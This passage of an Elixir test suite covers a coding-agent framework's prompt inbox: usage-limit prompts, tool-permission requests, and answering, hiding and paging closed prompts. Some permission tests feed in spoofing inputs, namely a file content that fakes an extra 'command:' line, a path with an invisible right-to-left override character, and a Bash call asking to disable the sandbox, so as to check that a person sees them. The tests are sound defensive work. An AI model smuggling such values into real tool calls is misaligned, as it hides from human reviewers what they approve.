    assert {:refused, :settled} = Prompts.answer(ctx.prompts, id, "move", "sam")
    assert {:ok, []} = Prompts.read(ctx.prompts, kind: "limit")
    share = Sessions.Share.entry(Sessions.Table.get(table, "test", "alpha"))
    assert %{"step" => "stay", "by" => "sam"} = share
  end

  # F-441's new-5 and F-441c: a `limit` prompt closes as `{:framework, :default}` only where the
  # healer acted at its deadline, marked on the row (`deadline_went`, this limit's `until`) by
  # the write that took it out of `prompt`. A row that left with no mark (a turn cleared it, a
  # person typed), or with the mark of another limit, closes as `passed`.
  test "a limit prompt closes as the default only when the healer acted at its deadline", ctx do
    {:ok, table} = Sessions.Table.open(Path.join(ctx.dir, "caf.db"))
    agents = [alpha: "idle", beta: "idle", gamma: "move", delta: "idle"]

    for {name, _} <- agents do
      name = Atom.to_string(name)
      row = %{host: "test", name: name, socket: name, account: "work", cwd: ctx.dir}
      id = Sessions.Table.starting(table, Map.merge(row, %{role: "parent", resume: nil}))
      Sessions.Table.update(table, id, status: "running")
      asked = %{"until" => 9, "step" => "prompt", "why" => "far", "deadline" => 77}
      assert {:ok, _} = Sessions.put_limit(ctx.sessions, name, asked)
    end

    Prompts.cue(ctx.prompts, %{topic: "sessions:test"})
    assert {:ok, [_, _, _, _]} = Prompts.read(ctx.prompts, kind: "limit")
    marks = %{alpha: 9, beta: nil, gamma: 9, delta: 8}

    for {name, step} <- agents do
      l = Sessions.Limit.of(Sessions.Table.get(table, "test", Atom.to_string(name)))
      l = Map.merge(l, %{"step" => step, "deadline_went" => marks[name]})
      assert {:ok, _} = Sessions.put_limit(ctx.sessions, Atom.to_string(name), l)
    end

    Prompts.cue(ctx.prompts, %{topic: "sessions:test"})
    assert {:ok, []} = Prompts.read(ctx.prompts, kind: "limit")

    for {name, by} <- [alpha: :default, beta: :passed, gamma: :default, delta: :passed] do
      assert {:ok, %{prompts: [%{status: "closed", by: {:framework, ^by}}]}} =
               Prompts.answered(ctx.prompts, agent: Atom.to_string(name))
    end
  end

  # F-441c's review: a deadline run through `Limits` and `Prompts` together. At its deadline the
  # healer goes on from a screen read as an ended turn, and the prompt closes as the default by
  # the row's mark alone, whether or not the word was claimed yet. A screen it could not place
  # stays a person's prompt; a turn that then clears the limit closes it as `passed`.
  test "a deadline through Limits closes its prompt as the default, an unplaced one as passed",
       ctx do
    {:ok, table} = Sessions.Table.open(Path.join(ctx.dir, "caf.db"))
    {:ok, agents} = Sessions.Agents.open(Path.join(ctx.dir, "caf.db"), "test")
    until = div(System.os_time(:millisecond), 1000) - 600

    for name <- ~w(alpha beta) do
      row = %{host: "test", name: name, socket: name, account: "work", cwd: ctx.dir}
      id = Sessions.Table.starting(table, Map.merge(row, %{role: "parent", resume: nil}))
      Sessions.Table.update(table, id, status: "running", session_id: "sid-" <> name)
      deadline = until * 1000 + 1_000
      asked = %{"until" => until, "step" => "prompt", "why" => "seen", "deadline" => deadline}
      asked = Map.put(asked, "line", "line-" <> name)
      assert {:ok, _} = Sessions.put_limit(ctx.sessions, name, asked)
    end

    Prompts.cue(ctx.prompts, %{topic: "sessions:test"})
    assert {:ok, [_, _]} = Prompts.read(ctx.prompts, kind: "limit")
    me = self()

    # Each transcript's last line is the row's own limit record, with no turn after it, so the
    # healer steps the row's `prompt` rather than reading a new limit or clearing it.
    record = %{"status" => "rejected", "resetsAt" => until, "rateLimitType" => "five_hour"}

    transcripts =
      for name <- ~w(alpha beta) do
        line = %{record: record, uuid: "line-" <> name, followed: false}
        %{session_id: "sid-" <> name, limit: line, ends_with_reply: false}
      end

    {:ok, healer} =
      Limits.start_link(
        agents: agents,
        sessions: ctx.sessions,
        acts: ctx.acts,
        watch: ctx.watch,
        host: "test",
        margin: 1_000,
        transcript: fn _account, sid ->
          {:ok, Enum.find(transcripts, &(&1.session_id == sid))}
        end,
        folds: fn -> {:ok, %{rows: []}} end,
        look: fn
          %{name: "alpha"} -> {:ok, %{state: :idle, box: :empty}}
          _unplaced -> {:ok, %{state: :running}}
        end,
        word: fn name, _text, key ->
          send(me, {:word, name, key})
          {:ok, {:queued, 1}}
        end
      )

    # The healer checks again on its own at once, so the row may be at `idle` or past it.
    assert {:ok, _} = Limits.check(healer)
    assert %{"step" => step, "deadline_went" => ^until} = limit_of(agents, "alpha")
    assert step in ~w(idle send)

    Prompts.cue(ctx.prompts, %{topic: "sessions:test"})
    assert {:ok, [%{agent: "beta"}]} = Prompts.read(ctx.prompts, kind: "limit")

    assert {:ok, %{prompts: [%{status: "closed", by: {:framework, :default}}]}} =
             Prompts.answered(ctx.prompts, agent: "alpha")

    assert {:ok, _} = Limits.check(healer)
    key = "limit:alpha:#{until}"
    assert_received {:word, "alpha", ^key}
    refute_received {:word, "beta", _}
    assert %{"step" => "prompt"} = limit_of(agents, "beta")

    assert {:ok, _} = Sessions.put_limit(ctx.sessions, "beta", nil)
    Prompts.cue(ctx.prompts, %{topic: "sessions:test"})

    assert {:ok, %{prompts: [%{status: "closed", by: {:framework, :passed}}]}} =
             Prompts.answered(ctx.prompts, agent: "beta")
  end

  defp limit_of(agents, name), do: Sessions.Agents.limit(Sessions.Agents.get(agents, name))

  test "a usage limit's limit and usage_credits prompts, each answered once", ctx do
    {:ok, table} = Sessions.Table.open(Path.join(ctx.dir, "caf.db"))
    row = %{host: "test", name: "alpha", socket: "alpha", account: "work", cwd: ctx.dir}
    id = Sessions.Table.starting(table, Map.merge(row, %{role: "parent", resume: nil}))
    Sessions.Table.update(table, id, status: "running")

    stop = "Stop and wait for limit to reset"
    credits = %{"until" => 9, "step" => "credits", "deadline" => 77, "window" => "seven_day"}
    credits = Map.put(credits, "options", [stop, "Wait here", "Use usage credits"])
    assert {:ok, _} = Sessions.put_limit(ctx.sessions, "alpha", credits)
    Prompts.cue(ctx.prompts, %{topic: "sessions:test"})

    assert {:ok, [%{id: "usage_credits:alpha:9" = cid, deadline: 77, options: options}]} =
             Prompts.read(ctx.prompts, kind: "usage_credits")

    assert options == [stop, "Use usage credits"]
    assert {:refused, {:bad, :choice}} = Prompts.answer(ctx.prompts, cid, "Wait here", "sam")
    assert {:ok, _} = Prompts.answer(ctx.prompts, cid, stop, "sam")
    assert {:refused, :settled} = Prompts.answer(ctx.prompts, cid, stop, "sam")

    asked = %{"until" => 9, "step" => "prompt", "why" => "a press whose outcome is unknown"}
    assert {:ok, _} = Sessions.put_limit(ctx.sessions, "alpha", asked)

    assert {:ok, [%{id: lid, kind: "limit", deadline: nil, options: ~w(go_on leave)}]} =
             Prompts.read(ctx.prompts, agent: "alpha", kind: "limit")

    assert {:ok, _} = Prompts.answer(ctx.prompts, lid, "leave", "sam")
    assert {:refused, :settled} = Prompts.answer(ctx.prompts, lid, "go_on", "sam")
    assert {:ok, []} = Prompts.read(ctx.prompts, kind: "limit")
  end

  defp question(header) do
    %{
      "header" => header,
      "question" => "Rebase or merge?",
      "multiSelect" => false,
      "options" => [
        %{"label" => "Rebase", "description" => "a straight history"},
        %{"label" => "Merge", "description" => "keeps the merge"}
      ]
    }
  end

  @rebase [%{"labels" => ["Rebase"], "text" => ""}]

  # F-345: the held request's tool and its input are fields, the input cut at 16 KiB, and its
  # `opened` fact keeps them, so the closed prompt reads them too.
  test "a permission's tool and input are fields, a large input cut at the bound", ctx do
    sid = started(ctx, "d1")
    command = String.duplicate("a", 40 * 1024)

    large = %{
      "tool_use_id" => "t1",
      "tool_name" => "Bash",
      "tool_input" => %{"command" => command}
    }

    holder = held(ctx, "PermissionRequest", sid, large)
    [id] = cued(ctx)

    assert {:ok, [p]} = Prompts.read(ctx.prompts)
    # A person reads the whole input, since a Yes rests on it (F-1049).
    assert p.text == asks("Bash", "command: " <> command)
    assert %{tool_name: "Bash", tool_input_cut: true} = p
    whole = JSON.encode!(%{"command" => command})
    assert p.tool_input == binary_part(whole, 0, 16 * 1024)

    assert {:ok, :sent} = Prompts.answer(ctx.prompts, id, "deny", "sam")
    assert {:decision, _} = Task.await(holder, scaled(5_000))
    Prompts.cue(ctx.prompts, %{topic: "intake"})

    assert {:ok, %{prompts: [closed]}} = Prompts.answered(ctx.prompts)
    assert %{id: ^id, tool_name: "Bash", tool_input_cut: true} = closed
    assert closed.tool_input == p.tool_input
  end

  test "a permission's small input is its whole JSON, and other kinds have no tool", ctx do
    sid = started(ctx, "d1")

    small = %{
      "tool_use_id" => "t2",
      "tool_name" => "Read",
      "tool_input" => %{"file_path" => "/a\u{202E}b\r"}
    }

    # Every other kind has the three fields, nil.
    {:ok, {:asked, ask}} = Mailbox.ask(ctx.mailbox, "d1", [question("Base")])
    assert cued(ctx) == ["ask:#{ask}"]
    assert {:ok, [a]} = Prompts.read(ctx.prompts, kind: "ask")
    assert %{tool_name: nil, tool_input: nil, tool_input_cut: nil} = a

    holder = held(ctx, "PermissionRequest", sid, small)
    [id] = cued(ctx)
    assert {:ok, [p]} = Prompts.read(ctx.prompts, kind: "permission")
    # A person can't see two of the characters, so the text has their codes (F-1014). The input is
    # the call's own.
    assert %{id: ^id, tool_name: "Read"} = p
    assert p.text == asks("Read", "file_path: /a\\u202Eb\\u000D")
    assert p.tool_input_cut == false
    assert JSON.decode!(p.tool_input) == small["tool_input"]
    assert {:ok, :sent} = Prompts.answer(ctx.prompts, id, "allow", "sam")
    assert {:decision, _} = Task.await(holder, scaled(5_000))
  end

  # F-1049: what stands beside a command or a path may be what a person would refuse.
  test "a permission's text has every key of its input", ctx do
    sid = started(ctx, "d1")

    for {tool, input, shown} <- [
          {"Bash", %{"command" => "make", "dangerouslyDisableSandbox" => true},
           "command: make\ndangerouslyDisableSandbox: true"},
          {"Bash", %{"command" => "make", "run_in_background" => true},
           "command: make\nrun_in_background: true"},
          {"Write", %{"file_path" => "/a", "content" => "one\ncommand: two"},
           "file_path: /a\ncontent: one\n  command: two"},
          {"Edit",
           %{
             "file_path" => "/a",
             "old_string" => "b",
             "new_string" => "c",
             "replace_all" => true
           }, "file_path: /a\nold_string: b\nnew_string: c\nreplace_all: true"},
          {"mcp__box__send", %{"to" => ["a", "b"], "body" => "hello"},
           ~s(body: hello\nto: ["a","b"])}
        ] do
      fields = %{"tool_use_id" => shown, "tool_name" => tool, "tool_input" => input}
      holder = held(ctx, "PermissionRequest", sid, fields)
      assert %{options: ["allow", "deny"]} = p = nth(ctx, 1)
      assert p.text == asks(tool, shown)
      assert {:ok, :sent} = Prompts.answer(ctx.prompts, p.id, "deny", "sam")
      assert {:decision, _} = Task.await(holder, scaled(5_000))
    end
  end

  test "a held call whose text is too long for a card names what is left out, and takes a deny",
       ctx do
    sid = started(ctx, "d1")
    input = %{"file_path" => "/a", "content" => String.duplicate("a", 65_536), "mode" => "x"}
    fields = %{"tool_name" => "Write", "tool_input" => input, "reason" => "It writes."}

    for {event, allows} <- [
          {"PermissionRequest", ["allow"]},
          {"PermissionDenied", ["allow", "allow_once"]}
        ] do
      holder = held(ctx, event, sid, Map.put(fields, "tool_use_id", event))
      assert %{id: id, options: ["deny"]} = p = nth(ctx, 1)
      assert p.text =~ ~s(leaves out "content" (65545 bytes\), so nobody can allow it here)
      assert p.text =~ "\nfile_path: /a\nmode: x\n"
      assert Enum.sort(Map.keys(p.refuses)) == allows

      for allow <- allows,
          do: assert({:refused, {:withheld, _}} = Prompts.answer(ctx.prompts, id, allow, "sam"))

      if event == "PermissionRequest" do
        assert {:ok, :sent} = Prompts.answer(ctx.prompts, id, "deny", "sam")
        assert {:decision, _} = Task.await(holder, scaled(5_000))
      else
        refute p.text =~ "allow_once"
      end
    end
  end

  test "a permission's input is cut on a character's boundary at the configured bound", ctx do
    :ok = stop_supervised(Prompts)
    prompts = start_supervised!({Prompts, Keyword.put(ctx.popts, :tool_input_bound, 13)})
    ctx = %{ctx | prompts: prompts}
    sid = started(ctx, "d1")
    # `{"command":"` is 12 bytes; the bound falls inside the two bytes of "é".
    fields = %{"tool_use_id" => "t1", "tool_name" => "Bash", "tool_input" => %{"command" => "éé"}}
    _holder = held(ctx, "PermissionRequest", sid, fields)
    [_id] = cued(ctx)

    assert {:ok, [p]} = Prompts.read(prompts)
    assert %{tool_input: ~s({"command":"), tool_input_cut: true} = p
  end

  # F-345: an `opened` fact written before the fields reads them nil, not an error.
  test "a closed prompt whose opened fact has no tool fields reads them nil", ctx do
    detail = %{prompt: "permission:900", kind: "permission", agent: "d1", text: "Bash ls"}
    detail = Map.merge(detail, %{options: ["allow", "deny"], opened_at: 1_000})
    key = [state: "opened:test:permission:900"]

    assert {:ok, _} =
             Acts.record(
               ctx.acts,
               "prompts:test",
               "d1",
               :opened,
               :verified,
               [detail: detail],
               key
             )

    assert {:ok, %{prompts: [closed]}} = Prompts.answered(ctx.prompts)
    assert %{id: "permission:900", text: "Bash ls", tool_name: nil, tool_input: nil} = closed
    assert closed.tool_input_cut == nil
  end

  # F-254: a closed prompt reads from the ledger alone, its `opened` fact and its answer's row.
  test "an answered dialog, an answered ask and a withdrawn ask read closed", ctx do
    claude = ScreenStandIn.write!(ctx.dir, "2.1.322", stand_in_idle(), dialogs: [:trust])
    launch = SessionsSetup.launch(ctx, :at_start) |> Keyword.put(:claude, claude)

    assert {:unknown, {:dialog, :trust}} =
             Sessions.start(ctx.sessions, "alpha", ctx.account, launch)

    Prompts.cue(ctx.prompts, %{topic: "sessions:test"})
    assert_receive {:prompts, %{topic: "prompts", ids: ["dialog:alpha:" <> _ = dialog]}}

    {:ok, {:asked, one}} = Mailbox.ask(ctx.mailbox, "d1", [question("Base")])
    assert cued(ctx) == ["ask:#{one}"]
    {:ok, {:asked, two}} = Mailbox.ask(ctx.mailbox, "d1", [question("Again")])
    assert cued(ctx) == ["ask:#{two}"]

    # Open prompts are not closed ones.
    assert {:ok, %{prompts: [], next: nil}} = Prompts.answered(ctx.prompts)

    before = System.os_time(:millisecond)
    assert {:ok, :sent} = Prompts.answer(ctx.prompts, dialog, @trust, "sam")
    assert {:ok, _} = Prompts.answer(ctx.prompts, "ask:#{one}", @rebase, "d1-parent")
    # Who answered goes on the answer row, and the asker's check names them (F-468).
    assert {:ok, %{answered_by: "d1-parent", labels: [["Rebase"]]}} =
             Mailbox.check_answer(ctx.mailbox, "d1", one)

    withdraw = {:withdraw, "Dismissed."}
    assert {:ok, _} = Prompts.answer(ctx.prompts, "ask:#{two}", withdraw, "kim")
    after_all = System.os_time(:millisecond)

    # `Sessions` tells the press's caller before it marks the press `sent` on the row, and that
    # write waits while the store is busy (F-792). Until then the dialog is open, `answering`,
    # so the page leaves it out. Its row's write is announced (F-852).
    left_open(ctx, dialog)

    assert {:ok, %{prompts: [withdrawn, answered, pressed], next: nil}} =
             Prompts.answered(ctx.prompts)

    assert %{id: "ask:" <> _, kind: "ask", status: "withdrawn", agent: "d1"} = withdrawn

    assert %{by: "kim", reason: "Dismissed.", choice: nil, text: "Again: Rebase or merge?"} =
             withdrawn

    assert %{status: "answered", by: "d1-parent", reason: nil} = answered
    assert answered.choice == [%{"labels" => ["Rebase"], "text" => ""}]
    assert [%{"header" => "Base"}] = answered.options

    assert %{id: ^dialog, kind: "dialog", status: "answered", agent: "alpha", by: "sam"} = pressed
    assert %{choice: @trust, text: "trust dialog"} = pressed

    for p <- [withdrawn, answered, pressed] do
      assert p.at in before..after_all and is_integer(p.opened_at)
    end

    # F-270: a bad filter names its key.
    assert {:refused, {:bad, :limit}} = Prompts.answered(ctx.prompts, limit: 0)
    assert {:refused, {:bad, :limit}} = Prompts.answered(ctx.prompts, limit: 201)
    assert {:refused, {:bad, :kind}} = Prompts.answered(ctx.prompts, kind: "ask")
    assert {:refused, {:bad, :agent}} = Prompts.answered(ctx.prompts, agent: 7)
    assert {:refused, {:bad, :filter}} = Prompts.answered(ctx.prompts, %{limit: 2})

    # F-270: one agent's, in the ledger's query: the asks are d1's, the dialog alpha's.
    assert {:ok, %{prompts: [^withdrawn, ^answered], next: nil}} =
             Prompts.answered(ctx.prompts, agent: "d1")

    assert {:ok, %{prompts: [^pressed], next: nil}} =
             Prompts.answered(ctx.prompts, agent: "alpha")

    assert {:ok, %{prompts: [^withdrawn], next: next}} =
             Prompts.answered(ctx.prompts, agent: "d1", limit: 1)

    assert {:ok, %{prompts: [^answered]}} =
             Prompts.answered(ctx.prompts, agent: "d1", before: next)

    assert {:ok, %{prompts: [], next: nil}} = Prompts.answered(ctx.prompts, agent: "nobody")
  end

  # F-270 (F-254's new-1): a prompt the framework closed names who closed it, never nil. A hold
  # that ends at its deadline is the framework's `expired`, seen as it closed; one that closed
  # while the inbox was down is named by the first page that finds it, from its owner's row,
  # with no time. Each close is one fact.
  test "a hold the framework expired reads closed by the framework, seen live or found late",
       ctx do
    :ok = stop_supervised(Prompts)
    :ok = stop_supervised(Intake)
    me = self()
    db = Path.join(ctx.dir, "caf.db")
    # Holds that end at 1 s: the deadline the framework's own close is.
    intake =
      start_supervised!(
        {Intake, db: db, host: "test", notify: &send(me, {:cue, &1}), deadline: 1_000}
      )

    popts = Keyword.put(ctx.popts, :intake, intake)
    prompts = start_supervised!({Prompts, popts})
    ctx = %{ctx | intake: intake, prompts: prompts}

    sid = started(ctx, "d1")
    fields = &%{"tool_use_id" => &1, "tool_name" => "Bash", "tool_input" => %{"command" => "ls"}}
    holder = held(ctx, "PermissionRequest", sid, fields.("t1"))
    [id] = cued(ctx)

    # It expires: the inbox sees it go, and writes who closed it.
    assert :released = Task.await(holder, scaled(10_000))
    assert [^id] = cued(ctx)

    assert {:ok, %{prompts: [%{id: ^id, status: "closed", choice: nil} = live]}} =
             Prompts.answered(prompts, agent: "d1")

    assert %{by: {:framework, :expired}, kind: "permission", reason: nil} = live

    assert is_integer(live.at) and live.at >= live.opened_at

    key = "closed:test:#{id}"

    assert {:ok, [%{actor: "prompts:test", target: "d1", state: ^key, detail: detail}]} =
             Acts.rows(ctx.acts, act: "closed")

    assert %{"prompt" => ^id, "by" => ["framework", "expired"]} = JSON.decode!(detail)

    # A second hold expires while the inbox is down: no read saw it close.
    holder = held(ctx, "PermissionRequest", sid, fields.("t2"))
    [late] = cued(ctx)
    # The cue goes out before the prompt's `opened` fact is written, in the same step.
    _ = :sys.get_state(prompts, scaled(5_000))
    :ok = stop_supervised(Prompts)
    assert :released = Task.await(holder, scaled(10_000))
    prompts = start_supervised!({Prompts, popts})

    assert {:ok, %{prompts: [%{id: ^late, by: {:framework, :expired}, at: nil}, ^live]}} =
             Prompts.answered(prompts, agent: "d1")

    # Found once: a second page reads the same, and the ledger holds one fact per close.
    assert {:ok, %{prompts: [%{id: ^late, at: nil}, ^live]}} = Prompts.answered(prompts)
    assert {:ok, [_, %{state: "closed:test:" <> ^late}]} = Acts.rows(ctx.acts, act: "closed")
  end

  # F-270: a startup dialog whose start was stopped before anyone answered it closed by its
  # agent's end, the framework's.
  test "a dialog whose start was stopped reads closed by the agent's end", ctx do
    claude = ScreenStandIn.write!(ctx.dir, "2.1.322", stand_in_idle(), dialogs: [:trust])
    launch = SessionsSetup.launch(ctx, :at_start) |> Keyword.put(:claude, claude)

    assert {:unknown, {:dialog, :trust}} =
             Sessions.start(ctx.sessions, "alpha", ctx.account, launch)

    Prompts.cue(ctx.prompts, %{topic: "sessions:test"})
    assert_receive {:prompts, %{topic: "prompts", ids: ["dialog:alpha:" <> _ = dialog]}}

    assert {:ok, _} = Sessions.stop(ctx.sessions, "alpha", press: @press)
    Prompts.cue(ctx.prompts, %{topic: "sessions:test"})
    assert_receive {:prompts, %{topic: "prompts", ids: [^dialog]}}, scaled(5_000)

    assert {:ok, %{prompts: [%{id: ^dialog, status: "closed", by: {:framework, :ended}}]}} =
             Prompts.answered(ctx.prompts, agent: "alpha")
  end

  # F-503b, fact 5 (`Stall.tla`'s PromptOwnerLive): a menu read on a session's screen leaves the
  # inbox once its session ends, closed by the framework, though the row keeps the last menu.
  test "a menu whose session ended is no prompt, and reads closed by the agent's end", ctx do
    id = menu_prompt(ctx)
    assert {:ok, [%{id: ^id, status: "open"}]} = Prompts.read(ctx.prompts)

    # A read lists the menu, but only the inbox's own pass on a cue records its open, and a busy
    # store skips that pass: the menu is ended only once its `opened` fact is written.
    {:ok, _} =
      await(
        fn ->
          Prompts.cue(ctx.prompts, %{topic: "sessions:test"})
          if MapSet.member?(state_of(ctx.prompts).opened, id), do: {:ok, id}
        end,
        scaled(5_000)
      )

    # Its process ends with the menu drawn, killed by the pid its stand-in recorded: `Sessions`
    # stops the row, which keeps the menu it read last.
    {:ok, agents} = Sessions.Agents.open(Path.join(ctx.dir, "caf.db"), "test")
    [pid] = File.ls!(Path.join(ctx.dir, "pids"))
    {_, 0} = System.cmd("kill", [pid])

    # Its close is written by the inbox's pass that no longer lists it, so the wait is on that
    # record, not on a read that no longer lists the menu.
    {:ok, [%{id: ^id, status: "closed", by: {:framework, :ended}}]} =
      await(
        fn ->
          # As the host's sampler does: the registry read first, then its cue.
          _ = CodingAgentFramework.Registry.read(ctx.registry)
          Sessions.cue(ctx.sessions, %{topic: "registry:test:work", ids: []})
          state_of(ctx.sessions)
          Prompts.cue(ctx.prompts, %{topic: "sessions:test"})
          row = Sessions.Agents.get(agents, "alpha")

          case Prompts.answered(ctx.prompts, agent: "alpha") do
            {:ok, %{prompts: [%{status: "closed"}] = closed}} -> {:ok, closed}
            other -> {other, row && Map.take(row, [:status, :reason, :pid])}
          end
        end,
        scaled(10_000)
      )

    assert {:ok, []} = Prompts.read(ctx.prompts)
    assert {:refused, :settled} = Prompts.answer(ctx.prompts, id, "Yes", "sam")
  end

  # F-254: a hidden prompt stays open and answerable; its mark is read only while it is open.
  test "a hidden prompt is still answered, reads closed with its answer, and unhide brings it back",
       ctx do
    {:ok, {:asked, one}} = Mailbox.ask(ctx.mailbox, "d1", [question("Base")])
    assert cued(ctx) == ["ask:#{one}"]
    {:ok, {:asked, two}} = Mailbox.ask(ctx.mailbox, "d1", [question("Again")])
    assert cued(ctx) == ["ask:#{two}"]
    {one, two} = {"ask:#{one}", "ask:#{two}"}

    assert {:ok, %{by: "sam", at: at}} = Prompts.hide(ctx.prompts, one, "sam")
    assert_receive {:prompts, %{topic: "prompts", ids: [^one]}}
    assert {:refused, {:hidden, %{by: "sam", at: ^at}}} = Prompts.hide(ctx.prompts, one, "kim")
    assert {:refused, :not_hidden} = Prompts.unhide(ctx.prompts, two, "sam")
    assert {:refused, {:bad, :who}} = Prompts.hide(ctx.prompts, two, "")
    assert {:refused, :no_prompt} = Prompts.hide(ctx.prompts, "ask:999", "sam")

    assert {:ok, [%{id: ^one, hidden: %{by: "sam", at: ^at}}, %{id: ^two, hidden: nil}]} =
             Prompts.read(ctx.prompts)

    assert {:ok, [%{id: ^two}]} = Prompts.read(ctx.prompts, hidden: false)
    assert {:ok, [%{id: ^one}]} = Prompts.read(ctx.prompts, hidden: true)
    assert {:refused, {:bad, :filter}} = Prompts.read(ctx.prompts, hidden: "no")

    # Unhide brings it back, and a second hide is taken again.
    assert {:ok, nil} = Prompts.unhide(ctx.prompts, one, "kim")
    assert_receive {:prompts, %{topic: "prompts", ids: [^one]}}
    assert {:ok, [_, _]} = Prompts.read(ctx.prompts, hidden: false)
    assert {:ok, %{by: "kim"}} = Prompts.hide(ctx.prompts, one, "kim")

    # Hidden, it is answered as any prompt, and reads closed with its answer.
    assert {:ok, _} = Prompts.answer(ctx.prompts, one, @rebase, "sam")
    assert {:ok, [%{id: ^two}]} = Prompts.read(ctx.prompts)
    assert {:refused, :settled} = Prompts.hide(ctx.prompts, one, "sam")

    assert {:ok, %{prompts: [%{id: ^one, status: "answered", by: "sam", choice: choice}]}} =
             Prompts.answered(ctx.prompts)

    assert choice == @rebase
  end

  # F-254: pages newest open first, within the limit, the next from the last page's cursor.
  test "closed prompts page newest first within the bound", ctx do
    ids =
      for n <- 1..5 do
        {:ok, {:asked, id}} = Mailbox.ask(ctx.mailbox, "d1", [question("Q#{n}")])
        assert cued(ctx) == ["ask:#{id}"]
        "ask:#{id}"
      end

    # One stays open, and is on no page.
    for id <- Enum.take(ids, 4), do: {:ok, _} = Prompts.answer(ctx.prompts, id, @rebase, "sam")
    [a, b, c, d, _open] = ids

    assert {:ok, %{prompts: [%{id: ^d}, %{id: ^c}], next: next}} =
             Prompts.answered(ctx.prompts, limit: 2)

    assert {:ok, %{prompts: [%{id: ^b}, %{id: ^a}], next: last}} =
             Prompts.answered(ctx.prompts, limit: 2, before: next)

    assert {:ok, %{prompts: [], next: nil}} =
             Prompts.answered(ctx.prompts, limit: 2, before: last)

    assert {:ok, %{prompts: [_, _, _, _], next: nil}} = Prompts.answered(ctx.prompts)
  end

  # F-295: an answer's row in `Acts` settled late, as a loaded host settles it. `SlowSettle`
  # holds the caller's settle until the test lets it go, so the owner's cue is read first.
  defp slowly(ctx) do
    :ok = stop_supervised(Prompts)
    acts = start_supervised!({SlowSettle, {ctx.acts, self()}})
    popts = Keyword.put(ctx.popts, :acts, acts)
    %{ctx | prompts: start_supervised!({Prompts, popts})}
  end

  # The cues a step before left: the inbox's pending reads are done first, so none comes later.
  defp quiet(ctx) do
    {:ok, _} = Prompts.read(ctx.prompts)

    receive do
      {:prompts, _} -> quiet(ctx)
      {:cue, _} -> quiet(ctx)
    after
      0 -> :ok
    end
  end

  # An ask answered (or withdrawn) through the inbox whose answer row settles only once the
  # inbox has read the Mailbox's cue: what a reader on each `prompts` cue finds, before and
  # after the settle.
  defp answered_slowly(ctx, header, choice) do
    quiet(ctx)
    {:ok, {:asked, n}} = Mailbox.ask(ctx.mailbox, "d1", [question(header)])
    id = "ask:#{n}"
    assert cued(ctx) == [id]

    answer = Task.async(fn -> Prompts.answer(ctx.prompts, id, choice, "sam") end)
    assert_receive {:settling, slow}, scaled(5_000)

    # The Mailbox stored the answer and cued: the inbox reads that cue before the row settles.
    assert cued(ctx) == [id]
    before = {Prompts.read(ctx.prompts), Prompts.answered(ctx.prompts)}

    SlowSettle.go(slow)
    assert {:ok, _} = Task.await(answer, scaled(5_000))
    # The next cue that names it, with nothing but the settle to make it.
    assert cued(ctx) == [id]
    {id, before, {Prompts.read(ctx.prompts), Prompts.answered(ctx.prompts)}}
  end

  test "a reader on each prompts cue finds an ask answering, then answered: never only gone",
       ctx do
    ctx = slowly(ctx)

    for {header, choice, status} <- [
          {"Base", @rebase, "answered"},
          {"Again", {:withdraw, "Dismissed."}, "withdrawn"}
        ] do
      {id, before, later} = answered_slowly(ctx, header, choice)

      assert {{:ok, [%{id: ^id, status: "answering"}]}, {:ok, %{prompts: shut}}} = before
      refute Enum.any?(shut, &(&1.id == id))

      assert {{:ok, []}, {:ok, %{prompts: [%{id: ^id} = p | _]}}} = later
      assert %{status: ^status, by: "sam"} = p
    end
  end

  test "the closed fact of an ask answered names its answerer, whenever its row settles", ctx do
    ctx = slowly(ctx)

    [one, two] =
      for {header, choice} <- [{"Base", @rebase}, {"Again", {:withdraw, "Dismissed."}}] do
        quiet(ctx)
        {:ok, {:asked, n}} = Mailbox.ask(ctx.mailbox, "d1", [question(header)])
        assert cued(ctx) == ["ask:#{n}"]
        answer = Task.async(fn -> Prompts.answer(ctx.prompts, "ask:#{n}", choice, "sam") end)
        assert_receive {:settling, slow}, scaled(5_000)
        assert cued(ctx) == ["ask:#{n}"]
        SlowSettle.go(slow)
        assert {:ok, _} = Task.await(answer, scaled(5_000))
        "ask:#{n}"
      end

    # A read after both settles, as the ledger's own cue would make: a close written before
    # its row settled is not written again.
    Prompts.cue(ctx.prompts, %{topic: "acts"})
    assert {:ok, []} = Prompts.read(ctx.prompts)

    {:ok, rows} = Acts.rows(ctx.acts, act: "closed")
    by = Map.new(rows, &{JSON.decode!(&1.detail)["prompt"], JSON.decode!(&1.detail)["by"]})
    assert by == %{one => "sam", two => "sam"}
  end

  # F-297: an ask answered slowly up to the hand: the Mailbox took the answer and cued, and the
  # inbox read that cue, listing it `answering`, while its row is still claimed. The caller runs
  # unlinked, so a test can end it there.
  defp handed(ctx, header) do
    quiet(ctx)
    {:ok, {:asked, n}} = Mailbox.ask(ctx.mailbox, "d1", [question(header)])
    id = "ask:#{n}"
    assert cued(ctx) == [id]

    caller = spawn(fn -> Prompts.answer(ctx.prompts, id, @rebase, "sam") end)
    assert_receive {:settling, slow}, scaled(5_000)
    assert cued(ctx) == [id]
    assert {:ok, [%{id: ^id, status: "answering"}]} = Prompts.read(ctx.prompts)
    quiet(ctx)
    {id, caller, slow}
  end

  defp closed_facts(acts) do
    {:ok, rows} = Acts.rows(acts, act: "closed")
    Map.new(rows, &{JSON.decode!(&1.detail)["prompt"], JSON.decode!(&1.detail)})
  end

  test "a caller ended between the hand and the settle closes its ask unknown, by its answerer",
       ctx do
    ctx = slowly(ctx)
    {id, caller, _slow} = handed(ctx, "Base")

    # The caller ends with its row claimed; the next start interrupts the row, and the inbox
    # starts again after it.
    Process.exit(caller, :kill)
    :ok = stop_supervised(Prompts)
    :ok = stop_supervised(SlowSettle)
    :ok = stop_supervised(Acts)
    acts_opts = [db: Path.join(ctx.dir, "caf.db"), start_id: "s2", host: "test", instance: "t"]
    acts = start_supervised!({Acts, acts_opts})
    assert {:ok, [%{status: "interrupted"}]} = Acts.rows(acts, act: "answer")
    prompts = start_supervised!({Prompts, Keyword.put(ctx.popts, :acts, acts)})

    # Its first read lets it go, cues it, and writes its fact: the answerer, outcome unknown.
    assert_receive {:prompts, %{topic: "prompts", ids: [^id]}}, scaled(5_000)
    assert {:ok, []} = Prompts.read(prompts)

    assert %{^id => %{"by" => "sam", "outcome" => "unknown", "late" => true}} =
             closed_facts(acts)

    assert {:ok, %{prompts: [%{id: ^id} = p]}} = Prompts.answered(prompts)
    assert %{status: "unknown", by: "sam", reason: "interrupted", choice: choice} = p
    assert choice == @rebase
  end

  test "an inbox restarted while an answer's row is open lists it answering, and writes its fact",
       ctx do
    ctx = slowly(ctx)
